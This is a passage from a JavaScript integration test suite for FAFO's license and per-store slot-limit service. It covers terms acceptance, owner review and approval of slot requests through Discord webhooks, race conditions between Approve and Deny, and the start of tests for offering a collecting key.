    assert.equal(webhookPosts.at(-1).content, `🔑 New FAFO license issued to **@frank** (Discord ID ${USERS.frank.id}).\n${acceptedLine(fl.terms.at)}`);
    const again = await termsPost(state, { agree: "1", action: "accept" });
    assert.equal(again.status, 200);
    const twice = await again.text();
    assert.match(twice, /Go back to FAFO\. It has your key\./); assert.ok(!twice.includes(s.key), "as the callback loaded again says it");
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, posts + 1, "no second notice");
    assert.equal((await signIn(rid(), "frank")).terms, false, "and never again");
  });
  await test("a new user from the web version gets Back to FAFO and their key once they accept", async () => {
    await new Promise((ok) => setTimeout(ok, 300));
    const posts = webhookPosts.length, r = rid();
    const x = await webSignIn(r, "tia", "https://app.fafoaco.com", "", { accept: false });
    assert.equal(x.terms, true); assert.equal(x.page.status, 200);
    assert.deepEqual(await getJson("/discord/status/" + r), { status: "pending" });
    const res = await termsPost(x.state, { agree: "1", action: "accept" });
    assert.equal(res.status, 200);
    const html = await res.text();
    const s = await getJson("/discord/status/" + r);
    assert.equal(s.status, "issued"); assert.match(s.key, /^PVLT-/);
    assert.ok(html.includes("<h2>You&#39;re all set</h2><p>Go back to FAFO: your master password opens your vault there, or you choose one if you&#39;re new. It keeps your profiles and cards private.</p><p class=\"go\"><button class=\"go\" id=\"back\" type=\"button\">Back to FAFO</button></p>"),
      "the web key page a new user got before the terms, as it was");
    assert.ok(html.includes('location.replace("https://app.fafoaco.com/")'), "Back to FAFO on its address");
    assert.ok(html.includes(`<p class="small">Your license key, in case you need it later:</p><p class="key">${s.key}</p></main>`), "with the key");
    await new Promise((ok) => setTimeout(ok, 400));
    assert.equal(webhookPosts.length, posts + 1);
    assert.match(webhookPosts.at(-1).content, /^🔑 New FAFO license issued to \*\*@tia\*\* [^\n]*\nAccepted the Terms of Service \(November 13, 2026 version\) on /);
    // Later tests use up the hour's sign-ins from this address: this one doesn't count toward them.
    approvalSql(`UPDATE requests SET created_at = created_at - 3600000 WHERE r = '${r}'`);
  });

  // Each store has its own slot limit (2026-11-18, the owner: "Each retailer should have their own slot request. Example:
  // Costco --- 10, Pokemon Center --- 15, Target --- 30", then "the 20 slots cap should be per store"): 20 at Target, at
  // Pokémon Center and at Costco until the owner approves more, a request asks for a number per store (or one total, from a
  // FAFO before 1.9.158), and the owner approves a number per store.
  console.log("\nSlots (a limit per store, 2026-11-18)");
  const slots = (path, key, body) => fetch(BASE + path, { method: body ? "POST" : "GET", headers: { ...(key ? { authorization: "Bearer " + key } : {}), "content-type": "application/json" }, body: body && JSON.stringify(body) });
  const slotLink = (content) => (content.match(/\((http[^)]+\/slots\/review\/[^)]+)\)/) || [])[1];
  // The review page's form: `amounts` {target, pokemoncenter, costco} as n_<store>, or any other fields as they are. wrangler
  // dev closes a connection left idle while a test reads or writes the database (approvalSql takes a few seconds), and fetch
  // can reuse it just as it closes: tried again then, as the request never reached the worker (as fetchOnce, below).
  const slotFetch = async (url, opts, tries = 3) => { try { return await fetch(url, opts); } catch (e) { if (tries > 1 && e.cause && e.cause.code === "UND_ERR_SOCKET") return slotFetch(url, opts, tries - 1); throw e; } };
  const slotPost = (link, action, amounts, extra = {}) => slotFetch(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action,
    ...Object.fromEntries(Object.entries(amounts || {}).map(([k, v]) => ["n_" + k, String(v)])), ...extra }) });
  // Every answer's `limit`, the one limit FAFO before 1.9.158 reads across every store, is the smallest store's, never more
  // than a store allows (the review of 1.9.158: given the sum, that FAFO let a buyer switch on and submit 40 at Target).
  const limitOf = async (key) => {
    const d = await (await slotFetch(BASE + "/slots/limit", { headers: { authorization: "Bearer " + key } })).json();
    if (d.stores) assert.equal(d.limit, Math.min(...Object.values(d.stores)), "limit is the smallest store's: " + JSON.stringify(d));
    return d;
  };
  const lastPost = () => new Promise((ok) => setTimeout(() => ok(webhookPosts.at(-1).content), 400));
  const lastEdit = () => new Promise((ok) => setTimeout(() => ok(webhookEdits.at(-1).content), 400));
  const STORES20 = { target: 20, pokemoncenter: 20, costco: 20 };
  // The review page's row for a store: its name, its limit (now, or before the request once decided), what was asked
  // (green when more than its limit; "–" for a total asked for by an older FAFO), and its box.
  const limRow = (name, now, asked, up, key, value) => `<tr><th scope="row">${htmlEsc(name)}</th><td>${now}</td><td${up ? ' class="up"' : ""}>${asked}</td>`
    + `<td><input type="number" id="n_${key}" name="n_${key}" min="1" max="500" step="1" value="${value}" required aria-label="${htmlEsc(name)}: slots to allow"></td></tr>`;
  let frankLink;
  await test("the limit needs a valid license key", async () => {
    assert.equal((await slots("/slots/limit")).status, 401);
    assert.equal((await slots("/slots/limit", "PVLT-AAAA-BBBB-CCCC-DDDD")).status, 401);
    assert.equal((await slots("/slots/limit", "not a key")).status, 401);
  });
  await test("everyone starts at 20 slots at each store; limit, for FAFO before 1.9.158, is the smallest store's", async () => {
    assert.deepEqual(await limitOf(frankKey), { limit: 20, stores: STORES20, base: 20, request: null, canRequest: true, discord: "frank" }, "and the Discord name its batches go by (2026-12-12)");
  });
  await test("keys made by hand (the GitHub list) work too", async () => {
    const lim = await limitOf(GH_KEY.toLowerCase());
    assert.deepEqual([lim.limit, lim.stores, lim.base], [20, STORES20, 20]);
  });
  await test("a number the owner approved before (one across every store) is each store's now", async () => {
    approvalSql(`INSERT INTO slot_limits (key_hash, slot_limit, updated_at) VALUES ('${ghHash}', 30, ${Date.now()})`);
    const lim = await limitOf(GH_KEY);
    assert.deepEqual([lim.limit, lim.stores, lim.base], [30, { target: 30, pokemoncenter: 30, costco: 30 }, 30], "30, not 90, for FAFO before 1.9.158");
  });
  await test("a request per store: below a store's limit, raising none, over 500 or not a whole number is refused, in words", async () => {
    const bad = async (body) => { const r = await slots("/slots/request", frankKey, body); assert.equal(r.status, 400, JSON.stringify(body)); return (await r.json()).error; };
    assert.equal(await bad({ stores: { target: 19, pokemoncenter: 30 } }), "Target's limit is 20 now: ask for 20 or more there.");
    assert.equal(await bad({ stores: { target: 20 } }), "Ask for more than its limit at one store at least (now Target 20 · Pokémon Center 20 · Costco 20).");
    assert.equal(await bad({ stores: {} }), "Ask for more than its limit at one store at least (now Target 20 · Pokémon Center 20 · Costco 20).", "a store left out keeps its limit");
    assert.equal(await bad({ stores: { costco: 501 } }), "Ask for at most 500 slots at Costco.");
    assert.equal(await bad({ stores: { target: 30.5 } }), "Put a whole number of slots for Target.");
    assert.equal(await bad({ stores: { pokemoncenter: "lots" } }), "Put a whole number of slots for Pokémon Center.");
    // One total, from FAFO before 1.9.158: more than the one limit it shows (the smallest store's), and at most 500.
    assert.equal(await bad({ requested: 20 }), "Ask for more than 20 slots, and at most 500.");
    assert.equal(await bad({ requested: 501 }), "Ask for more than 20 slots, and at most 500.");
    await bad({ requested: "lots" }); await bad({});
    assert.equal((await limitOf(frankKey)).request, null, "nothing asked");
  });
  await test("a request is posted to the owner's channel with each store's numbers and a review link", async () => {
    const before = webhookPosts.length;
    const r = await (await slots("/slots/request", frankKey, { stores: { target: 30, pokemoncenter: "25" }, name: "Frank_the_*shopper*", note: "Big drop\nthis weekend" })).json();
    assert.equal(r.status, "pending"); assert.equal(r.request.requested, 75, "the sum, for FAFO before 1.9.158");
    assert.deepEqual(r.request.stores, { target: { current: 20, requested: 30, granted: null }, pokemoncenter: { current: 20, requested: 25, granted: null }, costco: { current: 20, requested: 20, granted: null } });
    const m = await lastPost();
    assert.equal(webhookPosts.length, before + 1);
    assert.equal(m, `🎟️ **More slots requested** · **Frank\\_the\\_\\*shopper\\*** · @frank · license …${frankKey.slice(-4)}\nTarget 20 → **30** · Pokémon Center 20 → **25** · Costco stays 20\n> Big drop this weekend\n[Review: approve or deny](${slotLink(m)})`,
      "name markdown-escaped, the note on one line");
    frankLink = slotLink(m);
    assert.ok(frankLink.startsWith(BASE + "/slots/review/"));
    const lim = await limitOf(frankKey);
    assert.deepEqual([lim.limit, lim.stores], [20, STORES20]); assert.equal(lim.request.status, "pending"); assert.deepEqual(lim.request.stores, r.request.stores);
  });
  await test("asking again while one is waiting doesn't post again, and answers the one waiting", async () => {
    const before = webhookPosts.length;
    const r = await (await slots("/slots/request", frankKey, { stores: { target: 60 } })).json();
    assert.equal(r.status, "pending"); assert.equal(r.request.requested, 75); assert.equal(r.request.stores.target.requested, 30);
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookPosts.length, before);
  });
  await test("the review page needs the right token, shows each store's numbers in a table (no .sr class) and changes nothing by itself", async () => {
    assert.equal((await fetch(frankLink.replace(/t=[^&]+/, "t=nope"))).status, 404);
    assert.equal((await slotPost(frankLink.replace(/t=[^&]+/, "t=nope"), "approve", { target: 30, pokemoncenter: 25, costco: 20 })).status, 404);
    const html = await (await fetch(frankLink)).text();
    assert.ok(html.includes("<h2>Slot request</h2><p>Waiting for your decision</p>"));
    assert.ok(html.includes('<p class="who">Frank_the_*shopper* · @frank</p>'));
    assert.match(html, new RegExp(`<p class="small">License …${frankKey.slice(-4)}<br>Requested [A-Z][a-z]{2} \\d{1,2}, \\d{4}, \\d{1,2}:\\d{2} [AP]M E[SD]T</p>`), "when, in Eastern time");
    assert.ok(html.includes("<p class=\"small\">“Big drop this weekend”</p>"));
    assert.ok(html.includes('<table class="lim"><thead><tr><th scope="col">Store</th><th scope="col">Now</th><th scope="col">Asked</th><th scope="col">Allow</th></tr></thead>'));
    assert.ok(html.includes(`<tbody>${limRow("Target", 20, 30, true, "target", 30)}${limRow("Pokémon Center", 20, 25, true, "pokemoncenter", 25)}${limRow("Costco", 20, 20, false, "costco", 20)}</tbody></table>`), "Allow starts at what was asked");
    assert.equal(html.match(/class="sr"/g).length, 1, "only the logo's words for screen readers: the table isn't hidden");
    assert.ok(!html.includes("in total"), "no total line");
    assert.ok(html.includes('<button class="ok" type="submit" name="action" value="approve">Approve</button><button class="no" type="submit" name="action" value="deny" formnovalidate>Deny</button>'));
    assert.deepEqual((await limitOf(frankKey)).stores, STORES20);
  });
  await test("approving with other amounts sets each store's limit, and the channel message says so", async () => {
    const res = await slotPost(frankLink, "approve", { target: 35, pokemoncenter: 25, costco: 22 });
    const html = await res.text();
    assert.ok(html.includes("<p>Approved. Their limits are now Target 35 · Pokémon Center 25 · Costco 22.</p>"));
    assert.ok(html.includes('<th scope="col">Before</th>') && html.includes(">Change amounts</button>"), "once decided");
    assert.ok(html.includes(limRow("Costco", 20, 20, false, "costco", 22)), "the box has what was approved");
    const lim = await limitOf(frankKey);
    assert.deepEqual([lim.limit, lim.stores, lim.base], [22, { target: 35, pokemoncenter: 25, costco: 22 }, 20]);
    assert.deepEqual([lim.request.status, lim.request.granted], ["approved", 82]);
    assert.deepEqual(lim.request.stores, { target: { current: 20, requested: 30, granted: 35 }, pokemoncenter: { current: 20, requested: 25, granted: 25 }, costco: { current: 20, requested: 20, granted: 22 } });
    const e = await lastEdit();
    assert.equal(e, `✅ **Approved: Target 35 · Pokémon Center 25 · Costco 22** · **Frank\\_the\\_\\*shopper\\*** · @frank · license …${frankKey.slice(-4)}\nTarget 20 → **30** · Pokémon Center 20 → **25** · Costco stays 20\n> Big drop this weekend\n[Change decision](${frankLink})`);
    assert.ok((await (await fetch(frankLink)).text()).includes("<p>Approved: Target 35 · Pokémon Center 25 · Costco 22</p>"), "the page opened again");
  });
  await test("an amount out of range, not a whole number or missing changes nothing on the review page", async () => {
    const edits = webhookEdits.length;
    for (const [amounts, extra] of [[{ target: 35, pokemoncenter: 0, costco: 22 }], [{ target: 501, pokemoncenter: 25, costco: 22 }], [{ target: "2.5", pokemoncenter: 25, costco: 22 }],
      [{ target: 35, pokemoncenter: 25 }], [{}, { amount: "40" }]]) {
      const html = await (await slotPost(frankLink, "approve", amounts, extra)).text();
      assert.ok(html.includes("<p>Choose between 1 and 500 slots at each store.</p>"), JSON.stringify(amounts));
      if (amounts.pokemoncenter === 0) assert.ok(html.includes(limRow("Pokémon Center", 20, 25, true, "pokemoncenter", 0)), "what was typed stays in its box");
    }
    assert.deepEqual((await limitOf(frankKey)).stores, { target: 35, pokemoncenter: 25, costco: 22 });
    await new Promise((ok) => setTimeout(ok, 300));
    assert.equal(webhookEdits.length, edits, "the message isn't edited");
  });
  await test("the amounts can be changed after approving", async () => {
    await slotPost(frankLink, "approve", { target: 40, pokemoncenter: 30, costco: 22 });
    const lim = await limitOf(frankKey);
    assert.deepEqual([lim.limit, lim.stores, lim.request.granted], [22, { target: 40, pokemoncenter: 30, costco: 22 }, 92]);
    assert.match(await lastEdit(), /^✅ \*\*Approved: Target 40 · Pokémon Center 30 · Costco 22\*\* · /);
  });
  await test("denying after approving puts each store's limit back", async () => {
    const html = await (await slotPost(frankLink, "deny")).text();
    assert.ok(html.includes("<p>Denied. Their limits are back to Target 20 · Pokémon Center 20 · Costco 20.</p>"));
    assert.ok(html.includes(">Approve</button></div>") && !html.includes('value="deny"'), "no Deny once denied");
    const lim = await limitOf(frankKey);
    assert.deepEqual([lim.limit, lim.stores, lim.request.status, lim.request.granted], [20, STORES20, "denied", null]);
    assert.equal(lim.request.stores.target.granted, null);
    assert.match(await lastEdit(), /^⛔ \*\*Slot request denied\*\* · .*\nTarget 20 → \*\*30\*\* · Pokémon Center 20 → \*\*25\*\* · Costco stays 20\n/);
  });
  await test("a denied request can be approved later", async () => {
    await slotPost(frankLink, "approve", { target: 30, pokemoncenter: 25, costco: 20 });
    const lim = await limitOf(frankKey);
    assert.deepEqual([lim.limit, lim.stores], [20, { target: 30, pokemoncenter: 25, costco: 20 }]);
  });
  await test("a revoked key can't ask or read its limit", async () => {
    await admin("/admin/revoke", { key: frankKey });
    assert.equal((await slots("/slots/limit", frankKey)).status, 401);
    assert.equal((await slots("/slots/request", frankKey, { stores: { target: 80 } })).status, 401);
    await admin("/admin/restore", { key: frankKey });
  });
  await test("at most 3 requests a day per license", async () => {
    for (const n of [41, 42]) {
      const r = await (await slots("/slots/request", frankKey, { stores: { target: n } })).json();
      assert.equal(r.status, "pending");
      assert.deepEqual(r.request.stores.target, { current: 30, requested: n, granted: null }, "from the limit it has now");
      await slotPost(slotLink(await lastPost()), "deny");
    }
    assert.equal((await slots("/slots/request", frankKey, { stores: { target: 43 } })).status, 429);
    assert.deepEqual((await limitOf(frankKey)).stores, { target: 30, pokemoncenter: 25, costco: 20 }, "denying a request that wasn't approved changes no limit");
  });
  let ghLink;
  await test("a FAFO before 1.9.158 asks for one total: kept with no store raised, and the owner chooses each store's", async () => {
    // GH_KEY has 30 at each store from its number from before (above), which its older FAFO shows as one limit: 30.
    assert.equal((await slots("/slots/request", GH_KEY, { requested: 30 })).status, 400, "at the one limit it shows");
    const r = await (await slots("/slots/request", GH_KEY, { requested: 40, name: "Gus" })).json();
    assert.equal(r.status, "pending"); assert.equal(r.request.requested, 40);
    assert.deepEqual(r.request.stores, { target: { current: 30, requested: 30, granted: null }, pokemoncenter: { current: 30, requested: 30, granted: null }, costco: { current: 30, requested: 30, granted: null } });
    const m = await lastPost();
    ghLink = slotLink(m);
    assert.equal(m, `🎟️ **More slots requested** · **Gus** · license …${GH_KEY.slice(-4)}\nAsked for **40** slots in total, from 30 (an older FAFO asks for one number for every store): you choose each store's when you approve\n[Review: approve or deny](${ghLink})`);
    const html = await (await fetch(ghLink)).text();
    assert.ok(html.includes("<p class=\"small\">They asked for <strong>40</strong> slots in total, from 30 (an older FAFO asks for one number for every store). Choose each store's below.</p>"));
    assert.ok(html.includes(`<tbody>${limRow("Target", 30, "–", false, "target", 30)}${limRow("Pokémon Center", 30, "–", false, "pokemoncenter", 30)}${limRow("Costco", 30, "–", false, "costco", 30)}</tbody>`),
      "the boxes start at each store's limit now");
    await slotPost(ghLink, "approve", { target: 40, pokemoncenter: 30, costco: 30 });
    const lim = await limitOf(GH_KEY);
    assert.deepEqual([lim.limit, lim.stores, lim.base, lim.request.granted], [30, { target: 40, pokemoncenter: 30, costco: 30 }, 30, 100]);
    assert.equal(await lastEdit(), `✅ **Approved: Target 40 · Pokémon Center 30 · Costco 30** · **Gus** · license …${GH_KEY.slice(-4)}\nAsked for **40** slots in total, from 30 (an older FAFO asks for one number for every store)\n[Change decision](${ghLink})`, "once decided, without what's left to do");
    await slotPost(ghLink, "deny");
    assert.deepEqual((await limitOf(GH_KEY)).stores, { target: 30, pokemoncenter: 30, costco: 30 }, "back to the number from before at each");
  });
  await test("a request from before 1.9.158 (one number, no rows per store) gets them when its page opens, and reviews the same way", async () => {
    const t0 = Date.now() - 2 * 86400000;
    // One waiting, and one approved under the one limit (20 → 35 across every store).
    approvalSql(`INSERT INTO slot_requests (id, key_hash, key_last4, name, discord_id, username, current_limit, requested, granted, note, status, review_token, created_at, decided_at, webhook_message_id) VALUES
      ('legacyWait0001', '${ghHash}', '${GH_KEY.slice(-4)}', 'Gus', NULL, NULL, 20, 40, NULL, 'Old ask', 'pending', 'legacyWaitToken0000000001', ${t0}, NULL, NULL),
      ('legacyDone0001', '${ghHash}', '${GH_KEY.slice(-4)}', 'Gus', NULL, NULL, 20, 35, 35, '', 'approved', 'legacyDoneToken0000000001', ${t0 - 1000}, ${t0}, 'legacyMsg0001')`);
    const wait = `${BASE}/slots/review/legacyWait0001?t=legacyWaitToken0000000001`, done = `${BASE}/slots/review/legacyDone0001?t=legacyDoneToken0000000001`;
    assert.equal(approvalRows("SELECT COUNT(*) AS n FROM slot_request_stores WHERE request_id LIKE 'legacy%'")[0].n, 0);
    let html = await (await fetch(wait)).text();
    assert.ok(html.includes("<p>Waiting for your decision</p>") && html.includes("<p class=\"small\">They asked for <strong>40</strong> slots, from 20, before each store had its own limit. Choose each store's below.</p>"), "asked before each store had its own limit");
    assert.ok(html.includes(`<tbody>${limRow("Target", 30, "–", false, "target", 30)}${limRow("Pokémon Center", 30, "–", false, "pokemoncenter", 30)}${limRow("Costco", 30, "–", false, "costco", 30)}</tbody>`),
      "each store's limit now, while it waits");
    assert.equal(approvalRows("SELECT COUNT(*) AS n FROM slot_request_stores WHERE request_id = 'legacyWait0001'")[0].n, 3, "kept");
    html = await (await slotPost(wait, "approve", { target: 45, pokemoncenter: 30, costco: 25 })).text();
    assert.ok(html.includes("<p>Approved. Their limits are now Target 45 · Pokémon Center 30 · Costco 25.</p>"));
    assert.deepEqual((await limitOf(GH_KEY)).stores, { target: 45, pokemoncenter: 30, costco: 25 });
    // The approved one: its stores were each given 35 from 20; denying it now puts each back to 20.
    html = await (await fetch(done)).text();
    assert.ok(html.includes("<p>Approved: Target 35 · Pokémon Center 35 · Costco 35</p>") && html.includes('<th scope="col">Before</th>'));
    assert.ok(html.includes(limRow("Target", 20, "–", false, "target", 35)));
    html = await (await slotPost(done, "deny")).text();
    assert.ok(html.includes("<p>Denied. Their limits are back to Target 20 · Pokémon Center 20 · Costco 20.</p>"));
    assert.deepEqual((await limitOf(GH_KEY)).stores, STORES20);
    // Its message, edited, says what it asked for, as it was asked.
    await new Promise((ok) => setTimeout(ok, 400));
    const e = webhookEdits.findLast((x) => x.id === "legacyMsg0001");
    assert.equal(e && e.content, `⛔ **Slot request denied** · **Gus** · license …${GH_KEY.slice(-4)}\nAsked for **35** slots, from 20, before each store had its own limit\n[Change decision](${done})`);
  });
  await test("admin lists the limits (each store's too) and the requests with their stores and review links, never a token or a key hash", async () => {
    const d = await (await admin("/admin/slots")).json();
    assert.equal(d.default, 20); assert.deepEqual(d.stores, ["target", "pokemoncenter", "costco"]);
    assert.deepEqual(d.limits.map((x) => [x.key_hash, x.slot_limit]), [[ghHash, 30]], "the number from before");
    const frank = d.storeLimits.find((x) => x.key_last4 === frankKey.slice(-4)), gh = d.storeLimits.find((x) => x.key_last4 === GH_KEY.slice(-4));
    assert.deepEqual([frank.username, frank.base, frank.stores, frank.limit, frank.total], ["frank", 20, { target: 30, pokemoncenter: 25, costco: 20 }, 20, 75]);
    assert.deepEqual([gh.username, gh.base, gh.stores, gh.limit, gh.total], [null, 30, STORES20, 20, 60]);
    assert.ok(d.storeLimits.every((x) => x.key_hash === undefined), "by last 4, never a hash");
    assert.equal(d.requests.length, 6);
    assert.ok(d.requests.every((q) => q.review_url.includes("/slots/review/") && q.review_token === undefined && q.key_hash === undefined));
    const f = d.requests.find((q) => q.review_url === frankLink);
    assert.deepEqual([f.status, f.current_limit, f.requested, f.granted], ["approved", 60, 75, 75]);
    assert.deepEqual(f.stores, { target: { current: 20, requested: 30, granted: 30 }, pokemoncenter: { current: 20, requested: 25, granted: 25 }, costco: { current: 20, requested: 20, granted: 20 } });
    assert.ok(d.requests.every((q) => q.stores), "every request here has its stores now");
    // As it was for the tests after: GH_KEY on the default at each store.
    approvalSql(`DELETE FROM slot_store_limits WHERE key_hash = '${ghHash}'`); approvalSql(`DELETE FROM slot_limits WHERE key_hash = '${ghHash}'`);
    assert.deepEqual((await limitOf(GH_KEY)).stores, STORES20);
  });
  await test("a FAFO before 1.9.158 gets the smallest store's limit as its one limit, and asks for a total from it", async () => {
    // Given the sum (60 to start), that FAFO let a buyer set their own Target cap to 40 and submit 40 slots there, where the
    // owner allows 20, and a buyer raised to 50 before got 150 (the review of 1.9.158).
    approvalSql(`INSERT INTO slot_store_limits (key_hash, store, slot_limit, updated_at) VALUES ('${ghHash}', 'target', 40, 1), ('${ghHash}', 'pokemoncenter', 25, 1)`);
    const lim = await limitOf(GH_KEY);
    assert.deepEqual([lim.limit, lim.stores], [20, { target: 40, pokemoncenter: 25, costco: 20 }]);
    assert.equal((await slots("/slots/request", GH_KEY, { requested: 20 })).status, 400, "not more than the one limit it shows");
    const r = await (await slots("/slots/request", GH_KEY, { requested: 25, name: "Gus" })).json();
    assert.deepEqual([r.status, r.request.requested], ["pending", 25]);
    const m = await lastPost(), link = slotLink(m);
    assert.equal(m, `🎟️ **More slots requested** · **Gus** · license …${GH_KEY.slice(-4)}\nAsked for **25** slots in total, from 20 (an older FAFO asks for one number for every store): you choose each store's when you approve\n[Review: approve or deny](${link})`,
      "from the one limit that FAFO showed");
    const html = await (await fetch(link)).text();
    assert.ok(html.includes(`<tbody>${limRow("Target", 40, "–", false, "target", 40)}${limRow("Pokémon Center", 25, "–", false, "pokemoncenter", 25)}${limRow("Costco", 20, "–", false, "costco", 20)}</tbody>`));
    assert.ok((await (await slotPost(link, "deny")).text()).includes("<p>Denied.</p>"));
    assert.deepEqual((await limitOf(GH_KEY)).stores, { target: 40, pokemoncenter: 25, costco: 20 }, "denying one that wasn't approved changes no limit");
    approvalSql(`DELETE FROM slot_store_limits WHERE key_hash = '${ghHash}'`);
  });
  await test("an Approve that commits while a Deny of the same request is under way is taken back: never Denied with the approved limits", async () => {
    // The owner has the review link open twice and presses Approve in one and Deny in the other. Here the Approve commits
    // after the Deny read the request (as waiting) and before its own batch: a trigger in the local database does what that
    // Approve's batch does when the Deny's page adds the rows of a request from before 2026-11-18 (slotRequestRows). The
    // Deny went by what it had read and left Target 30 · Pokémon Center 25 on a request that said Denied (the review of
    // 1.9.158); it reads whether it was approved inside its batch now.
    const t0 = Date.now() - 3 * 86400000;
    approvalSql(`INSERT INTO slot_requests (id, key_hash, key_last4, name, discord_id, username, current_limit, requested, granted, note, status, review_token, created_at, decided_at, webhook_message_id) VALUES
      ('raceWait0001', '${ghHash}', '${GH_KEY.slice(-4)}', 'Gus', NULL, NULL, 20, 40, NULL, '', 'pending', 'raceWaitToken00000000001', ${t0}, NULL, NULL)`);
    approvalSql(`CREATE TRIGGER slot_race_approve AFTER INSERT ON slot_request_stores WHEN NEW.request_id = 'raceWait0001' BEGIN
      UPDATE slot_requests SET status = 'approved', granted = 75, decided_at = ${t0 + 1000} WHERE id = 'raceWait0001';
      UPDATE slot_request_stores SET granted = CASE NEW.store WHEN 'target' THEN 30 WHEN 'pokemoncenter' THEN 25 ELSE 20 END WHERE request_id = NEW.request_id AND store = NEW.store;
      DELETE FROM slot_store_limits WHERE key_hash = '${ghHash}' AND store = NEW.store;
      INSERT INTO slot_store_limits (key_hash, store, slot_limit, updated_at) VALUES ('${ghHash}', NEW.store, CASE NEW.store WHEN 'target' THEN 30 WHEN 'pokemoncenter' THEN 25 ELSE 20 END, ${t0 + 1000});
    END`);
    try {
      const html = await (await slotPost(`${BASE}/slots/review/raceWait0001?t=raceWaitToken00000000001`, "deny")).text();
      const stores = (await limitOf(GH_KEY)).stores;
      const lims = approvalRows(`SELECT store, slot_limit FROM slot_store_limits WHERE key_hash = '${ghHash}' ORDER BY store`);
      assert.equal(lims.length, 3, "the Approve went in first: its rows are there");
      assert.ok(html.includes("<p>Denied. Their limits are back to Target 20 · Pokémon Center 20 · Costco 20.</p>"), "the page says what happened");
      assert.deepEqual(lims.map((x) => [x.store, x.slot_limit]), [["costco", 20], ["pokemoncenter", 20], ["target", 20]], "each store back to where it was");
      assert.deepEqual(stores, STORES20);
      assert.deepEqual(approvalRows("SELECT status, granted FROM slot_requests WHERE id = 'raceWait0001'"), [{ status: "denied", granted: null }]);
    } finally {
      await dropTriggerVerified("slot_race_approve");
      approvalSql(`DELETE FROM slot_store_limits WHERE key_hash = '${ghHash}'`);
    }
    assert.deepEqual((await limitOf(GH_KEY)).stores, STORES20);
  });
  await test("Approve and Deny pressed at once: whichever commits last decides, and the limits always match it", async () => {
    for (const [i, order] of [[1, ["approve", "deny"]], [2, ["deny", "approve"]], [3, ["approve", "deny"]]]) {
      const id = `raceBoth000${i}`, tok = `raceBothToken0000000000${i}`, t0 = Date.now() - 3 * 86400000 - i;
      approvalSql(`INSERT INTO slot_requests (id, key_hash, key_last4, name, current_limit, requested, note, status, review_token, created_at) VALUES
        ('${id}', '${ghHash}', '${GH_KEY.slice(-4)}', 'Gus', 60, 75, '', 'pending', '${tok}', ${t0});
        INSERT INTO slot_request_stores (request_id, store, current_limit, requested) VALUES ('${id}', 'target', 20, 30), ('${id}', 'pokemoncenter', 20, 25), ('${id}', 'costco', 20, 20)`);
      const link = `${BASE}/slots/review/${id}?t=${tok}`;
      await Promise.all(order.map((a) => slotPost(link, a, a === "approve" ? { target: 30, pokemoncenter: 25, costco: 20 } : null)));
      const stores = (await limitOf(GH_KEY)).stores;
      const [q] = approvalRows(`SELECT status, granted FROM slot_requests WHERE id = '${id}'`);
      if (q.status === "approved") assert.deepEqual([q.granted, stores], [75, { target: 30, pokemoncenter: 25, costco: 20 }], order.join(" + "));
      else assert.deepEqual([q.status, q.granted, stores], ["denied", null, STORES20], order.join(" + "));
      approvalSql(`DELETE FROM slot_store_limits WHERE key_hash = '${ghHash}'`);
    }
    assert.deepEqual((await limitOf(GH_KEY)).stores, STORES20, "as it was for the tests after");
  });
  console.log("\nSubmissions");
  const b64u = (b) => Buffer.from(b).toString("base64url");
  const newCollectKey = async () => {
    const kp = await crypto.subtle.generateKey({ name: "ECDH", namedCurve: "P-256" }, true, ["deriveBits"]);
    const raw = new Uint8Array(await crypto.subtle.exportKey("raw", kp.publicKey));
    const h = new Uint8Array(await crypto.subtle.digest("SHA-256", raw));
    const hex = Buffer.from(h).toString("hex").toUpperCase();
    return { pub: b64u(raw), keyId: hex.slice(0, 4) + "-" + hex.slice(4, 8), fingerprint: hex.slice(0, 32).match(/.{4}/g).join(" ") };
  };
  const fakeCode = (n = 200) => "PVSUB1." + b64u(crypto.getRandomValues(new Uint8Array(65))) + "." + b64u(crypto.getRandomValues(new Uint8Array(12))) + "." + b64u(crypto.getRandomValues(new Uint8Array(n)));
  const keyLink = (content) => (content.match(/\((http[^)]+\/submit\/review\/[^)]+)\)/) || [])[1];
  const keyPost = (link, action) => fetch(link.split("?")[0], { method: "POST", body: new URLSearchParams({ t: new URL(link).searchParams.get("t"), action }) });
  const ownerKey = await newCollectKey(), otherKey = await newCollectKey();
  let ownerLink;
  await test("there's no collecting key until the owner confirms one", async () => {
    assert.deepEqual(await getJson("/submit/key"), { pub: null, keyId: null });
    const r = await slots("/submissions", frankKey, { code: fakeCode(), keyId: ownerKey.keyId, slots: 1 });
    assert.equal(r.status, 409); assert.equal((await r.json()).error, "no collecting key");
  });
  await test("offering a key needs a license and a real P-256 key", async () => {
    assert.equal((await slots("/submit/key", null, { pub: ownerKey.pub })).status, 401);
    assert.equal((await slots("/submit/key", frankKey, { pub: "nope" })).status, 400);
    const bad = Buffer.from(ownerKey.pub, "base64url"); bad[64] ^= 1;   // no longer a point on the curve
    assert.equal((await slots("/submit/key", frankKey, { pub: b64u(bad) })).status, 400);
  });
  await test("an offer whose post failed is posted when the app offers it again", async () => {
    const k = await newCollectKey();
    webhookFail.push(500);
    assert.equal((await (await slots("/submit/key", frankKey, { pub: k.pub })).json()).status, "pending");
    await waitFor(() => webhookFail.length === 0, "the first post attempt to fail");   // the 500 was consumed, so no message id was recorded
    const before = webhookPosts.length;
    assert.equal((await (await slots("/submit/key", frankKey, { pub: k.pub })).json()).status, "pending");
    const m = await waitPost(before, "the re-offered key's post");
    assert.equal(webhookPosts.length, before + 1);
    await keyPost(keyLink(m.content), "deny");
  });
  await test("an offered key is posted to the channel with its key ID, and isn't used yet", async () => {
    const before = webhookPosts.length;
    const r = await (await slots("/submit/key", GH_KEY, { pub: ownerKey.pub, name: "Owner" })).json();
    assert.deepEqual(r, { status: "pending", keyId: ownerKey.keyId });
    const m = (await waitPost(before, "the offered key's post")).content;
    assert.equal(webhookPosts.length, before + 1);
    assert.match(m, new RegExp("with key " + ownerKey.keyId)); assert.match(m, /Only confirm if the key ID and fingerprint on the review page match your own FAFO/);
    ownerLink = keyLink(m); assert.ok(ownerLink);
    assert.equal((await getJson("/submit/key")).pub, null);
    assert.equal((await getJson("/submit/key?pub=" + ownerKey.pub)).mine, "pending");
    // Offering again dedups without re-posting only once the first post's message id is recorded; wait for that, and then the
    // no-post branch queues no ctx.waitUntil, so the count can be checked straight away with no sleep.
